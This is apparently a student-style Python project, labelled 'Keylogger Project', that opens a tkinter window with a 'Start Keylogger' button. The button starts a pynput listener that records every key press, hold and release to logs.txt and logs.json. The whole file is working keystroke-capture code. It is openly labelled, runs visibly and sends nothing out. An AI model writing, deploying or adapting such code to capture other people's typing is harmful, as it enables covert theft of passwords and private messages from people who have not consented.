import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

root = tk.Tk()
root.geometry("250x250")
root.title("Keylogger Project")

key_list = []
x = False
key_strokes = ""
listener = None


def update_txt_file(text):
    with open('logs.txt', 'w', encoding='utf-8') as key_stroke:
        key_stroke.write(text)


def update_json_file():
    with open('logs.json', 'w', encoding='utf-8') as key_log:
        json.dump(key_list, key_log, indent=2)


def on_press(key):
    global x
    if x == False:
        key_list.append({'Pressed': str(key)})
        x = True
    else:
        key_list.append({'Held': str(key)})

    update_json_file()


def on_release(key):
    global x, key_strokes
    key_list.append({'Released': str(key)})
    x = False

    key_strokes += str(key)
    update_txt_file(key_strokes)
    update_json_file()


def button_action():
    global listener
    print("[+] Running Keylogger Successfully!\n[!] Saving the key logs in 'logs.json'")

    if listener is None:
        listener = keyboard.Listener(
            on_press=on_press,
            on_release=on_release
        )
        listener.start() 


root.grid_columnconfigure(0, weight=1)
root.grid_columnconfigure(1, weight=1)
root.grid_columnconfigure(2, weight=1)

Label(root, text=" ").grid(row=0, column=0)
Label(root, text=" ").grid(row=1, column=0)

Label(
    root,
    text="Keylogger",
    font="Verdana 11 bold"
).grid(row=2, column=0, columnspan=3, pady=10)

Label(root, text=" ").grid(row=3, column=0)

Button(
    root,
    text="Start Keylogger",
    command=button_action,
    width=15
).grid(row=4, column=0, columnspan=3, pady=10)


root.mainloop()
